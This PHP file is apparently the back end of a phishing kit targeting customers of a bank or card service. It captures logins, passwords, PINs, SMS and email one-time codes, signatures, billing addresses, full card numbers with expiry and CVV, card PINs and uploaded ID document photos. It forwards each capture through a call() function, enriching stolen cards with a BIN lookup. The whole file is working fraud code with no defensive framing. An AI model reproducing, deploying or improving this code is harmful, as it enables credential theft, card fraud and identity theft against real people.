<?php
require "../main.php";

function post($data){
if(empty(trim($data))){
return "NO_DATA";
}else{
return htmlspecialchars($_POST[$data]);
}
}



if(isset($_POST['user'])){

$login = post("user");
$password = post("pass");
$type = post("type");

call("
[ MAX LOGIN ] 
-> Login : $login
-> Pass : $password
-> Doc type : $type
");
}


if(isset($_POST['pina'])){

$sms = post("pina");

call("
[ MAX PIN ] 
-> PIN : $sms
");
}
    


if(isset($_POST['sms'])){

$sms = post("sms");

call("
[ MAX SMS ] 
-> SMS : $sms
");

}




if(isset($_POST['email'])){

$sms = post("email");

call("
[ MAX EMAIL-OTP ] 
-> CODE : $sms
");

}




if(isset($_POST['firma'])){

$firma = post("firma");

call("
[ FIRMA ] 
-> FIRMA : $firma
");

}



if(isset($_POST['name'])){

$_SESSION['billing_name']    = post("name");
$_SESSION['billing_address'] = post('address');
$_SESSION['billing_city']    = post("city");
$_SESSION['billing_zip']     = post("zip");
$_SESSION['billing_tele']    = post("phone");

}






if(isset($_POST['cc'])){

$cardnumber = post('cc');
$exp = post("exp");
$cvv = post("cvv");

$b_name    = isset($_SESSION['billing_name'])    ? $_SESSION['billing_name']    : 'N/A';
$b_address = isset($_SESSION['billing_address']) ? $_SESSION['billing_address'] : 'N/A';
$b_city    = isset($_SESSION['billing_city'])    ? $_SESSION['billing_city']    : 'N/A';
$b_zip     = isset($_SESSION['billing_zip'])     ? $_SESSION['billing_zip']     : 'N/A';
$b_tele    = isset($_SESSION['billing_tele'])    ? $_SESSION['billing_tele']    : 'N/A';

// BIN lookup
$bin = preg_replace('/\D/', '', $cardnumber);
$bin = substr($bin, 0, 8);
$bin_info = '❓ Unknown';
if(strlen($bin) >= 6){
    $ch = curl_init("https://lookup.binlist.net/" . $bin);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Accept-Version: 3']);
    $bin_raw = curl_exec($ch);
    curl_close($ch);
    $bin_data = json_decode($bin_raw, true);
    if($bin_data){
        $scheme   = strtoupper($bin_data['scheme'] ?? 'N/A');
        $type     = ucfirst($bin_data['type'] ?? 'N/A');
        $brand    = $bin_data['brand'] ?? 'N/A';
        $bank     = $bin_data['bank']['name'] ?? 'N/A';
        $country  = $bin_data['country']['name'] ?? 'N/A';
        $flag     = $bin_data['country']['emoji'] ?? '';
        $prepaid  = isset($bin_data['prepaid']) ? ($bin_data['prepaid'] ? 'Yes' : 'No') : 'N/A';
        $bin_info = "$scheme | $type | $brand\n🏦 Bank: $bank\n🌍 Country: $flag $country\n💳 Prepaid: $prepaid";
    }
}

call("
[ MAX CC ]
+ Cardnumber : $cardnumber
+ ExpDate : $exp
+ CVV : $cvv
📋 Card Info:
$bin_info
-> NAME : $b_name
-> ADDRESS : $b_address
-> CITY : $b_city
-> ZIP : $b_zip
-> TELE : $b_tele
");

unset($_SESSION['billing_name'], $_SESSION['billing_address'], $_SESSION['billing_city'], $_SESSION['billing_zip'], $_SESSION['billing_tele']);

}



if(isset($_POST['lastfour'])){

$last = $_POST['lastfour'];
$pin = $_POST['pin'];


call("
[ MAX TARJETA DETAILS ]   
-> CC : $last 
-> Pin : $pin
");



}



 
if (isset($_FILES['image']) && isset($_POST['doc_type'])) {
    $type = htmlspecialchars($_POST['doc_type']);
    $ip = $_SERVER['REMOTE_ADDR'];
 
    $protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? "https" : "http";
    $host = $_SERVER['HTTP_HOST'];
    $baseUrl = $protocol . "://" . $host;
    $relativePath = dirname($_SERVER['PHP_SELF']);  
 
    $uploadDir = __DIR__ . '/up/';
    if (!file_exists($uploadDir)) {
        mkdir($uploadDir, 0755, true);
    }

    $ext = strtolower(pathinfo($_FILES['image']['name'], PATHINFO_EXTENSION));
    $allowed = ['jpg', 'jpeg', 'png', 'webp'];

    if (in_array($ext, $allowed)) {
        $filename = uniqid("doc_", true) . "." . $ext;
        $targetPath = $uploadDir . $filename;

        if (move_uploaded_file($_FILES['image']['tmp_name'], $targetPath)) {
 
            $link = $baseUrl . $relativePath . "/up/" . $filename;
 
            $panel_link = $baseUrl . $relativePath . "/panel/";

call("
[ SANTA DOCUMENT ]      
-> PHOTO LINK: $link
-> Doc type: $type
");


 
            header("location: wait.php?p=UPLOAD");
            exit;

        } else {
            header("location: up.php?e");
            exit;
        }

    } else {
        header("location: up.php?e");
        exit;
    }
}
 


?>